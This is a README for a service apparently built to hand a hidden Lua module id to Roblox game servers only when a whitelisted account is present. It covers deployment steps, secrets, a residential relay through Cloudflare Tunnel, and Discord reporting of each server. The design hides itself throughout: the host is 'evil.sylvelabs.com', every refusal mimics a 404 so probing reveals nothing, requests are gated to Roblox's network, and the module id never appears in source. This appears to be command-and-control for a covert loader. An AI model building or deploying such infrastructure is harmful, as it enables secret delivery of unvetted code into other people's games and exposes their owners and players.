# KittyClub Worker

Single endpoint. Roblox POSTs the job id plus the whole server roster, the worker
checks whether any whitelisted account (`sha512(userId..userName)`) is in that
server, and only then returns the main loader module id in headers. It also posts
a Discord embed in the background.

```
POST https://evil.sylvelabs.com/asset
body: {
  "jobId": "99b77b23-f268-468a-aea4-060126e4481b",
  "players": { "1234": "Builderman", "5678": "Shedletsky" }
}

204 No Content
x-kc-asset : <MAIN_ASSET secret>       main module, only for whitelisted servers
x-kc-pool  : <id1,id2,...>             main module pool
x-kc-hash  : <sha512(jobId)>           loader verifies this matches its own jobId
x-kc-user  : <sha512(userId..userName)>  whitelisted account that matched
x-kc-sig   : <sha256(asset|pool|hash|user|secret)[0:32]>
```

Every gate failure answers `404 {"error":"Not found"}`, the same as an unknown
path, so the endpoint never explains why it refused. The roster may also be sent
as `[{ userId, userName }]`, `[userId, userName]` or `"userId|userName"`, and a
single identity via `x-kc-userid` / `x-kc-username` headers. The place id comes
from Roblox's own `Roblox-Id` header, so the client never sends it.

## Home relay

Worker egress is a shared Cloudflare IP range, and Roblox throttles it
(`games lookup ... 429`), which is what turned embeds into `Unknown / 0 / 0`.

`relay/main.mjs` runs on your PC and does those Roblox calls from your
residential IP. Cloudflare Tunnel exposes it at `https://relay.sylvelabs.com`
(no inbound ports opened); the relay publishes that URL to
`POST /relay/register`, the Worker stores it in KV (`relay:url`, 15 min TTL) and
prefers it. No relay registered or unreachable → the Worker falls back to direct
fetches, so nothing breaks when the PC is off.

```
relay\start.cmd            loads relay\.env.local, starts tunnel + HTTP relay
relay/main.mjs             :8790 /health /game?place= /server?place=&job=
relay\.env.example         copy to .env.local: RELAY_SECRET, TUNNEL_TOKEN, ...
tools/cloudflared.exe       downloaded binary (gitignored)
```

`RELAY_SECRET` must match the Worker's `RELAY_TOKEN` secret; the relay's endpoints
answer 404 without it. The tunnel itself is a named tunnel (`kittyclub-relay`)
configured with one ingress rule: `relay.sylvelabs.com → http://127.0.0.1:8790`.

Check it from either side:

```bash
curl https://relay.sylvelabs.com/health
curl -H "x-kc-relay-token: $SECRET" https://evil.sylvelabs.com/relay/status
```

Heartbeat is every 4 minutes; if the relay is down for 15 minutes the KV entry
expires and the Worker goes back to direct fetches on its own.

## Deploy

### Render

`server.mjs` is a Node adapter around the same `src/index.js`, so nothing about
the gate changes — it just runs on a host whose egress Roblox does not 429 as
aggressively as Workers' shared IPs.

```
worker/server.mjs      node:http -> Request/Response bridge, PORT from env
render.yaml            blueprint (rootDir: worker, health check /health)
worker/Dockerfile      alternative: deploy as a Docker service
```

Set these environment variables in the Render dashboard (or via `render.yaml`):

| key | value |
| --- | --- |
| `MAIN_ASSET` | module id returned to whitelisted servers |
| `MAIN_POOL` | `76695209042346` |
| `KC_SECRET` | any random string |
| `KC_WHITELIST` | comma separated `sha512(userId..userName)` digests |
| `DISCORD_WEBHOOK` | your webhook url |
| `DEBUG_TOKEN` | optional, enables `/debug` with header `x-kc-debug` |

Start command `node server.mjs`, health check path `/health`, Node 20+.

The client IP is read from the left-most `X-Forwarded-For` entry, so the
`AS22697` check keeps working behind Render's proxy. Render's free plan sleeps
after inactivity (30-60s cold start), which is why `render.yaml` asks for
`starter`; a sleeping service will miss game requests.

### Cloudflare Workers

```bash
cd worker
npm install
npx wrangler login
npx wrangler secret put MAIN_ASSET      # module id returned to whitelisted servers
npx wrangler secret put MAIN_POOL       # "789,101,112"
npx wrangler secret put KC_SECRET       # any random string
npx wrangler secret put KC_WHITELIST    # comma separated sha512 digests
npx wrangler secret put DISCORD_WEBHOOK # your webhook url
npx wrangler deploy
```

The whitelist comes from `KC_WHITELIST` (comma or whitespace separated sha512
digests); an unset or empty value denies everyone. The module id lives only in
the `MAIN_ASSET` secret, never in source. Rotating access means updating that one
variable, not redeploying code.

Then put the Render URL + `/asset` into `Loaders/Loader2.lua` as `ENDPOINT`.

## Local testing

```bash
cp .dev.vars.example .dev.vars   # fill in real values
npm run dev
```

Then, since your machine is not on AS22697, set `DEV_TOKEN` in `.dev.vars` and send:

```bash
curl -X POST http://127.0.0.1:8787/asset \
  -H "content-type: application/json" \
  -H "x-kc-dev: local-test-token" \
  -H "roblox-id: 1234567890" \
  -H "user-agent: Roblox/WinInet" \
  -d '{"jobId":"99b77b23-f268-468a-aea4-060126e4481b","players":{"1":"test"}}' -i
```

## Notes

- ASN gate: `AS22697` prefixes pulled from RIPE once per isolate, cached 24h.
  Falls back to `128.116.0.0/16` if RIPE is unreachable.
- Refusals are indistinguishable from a wrong path (`404 {"error":"Not found"}`),
  so probing tells you nothing.
- The gate only proves a whitelisted account was in the server when the request
  was made; hashing stays on the worker, the loader never sees the list.
- Keep the zone's Bot Fight Mode / WAF off for `evil.sylvelabs.com` — Cloudflare
  will challenge Roblox's requests otherwise.
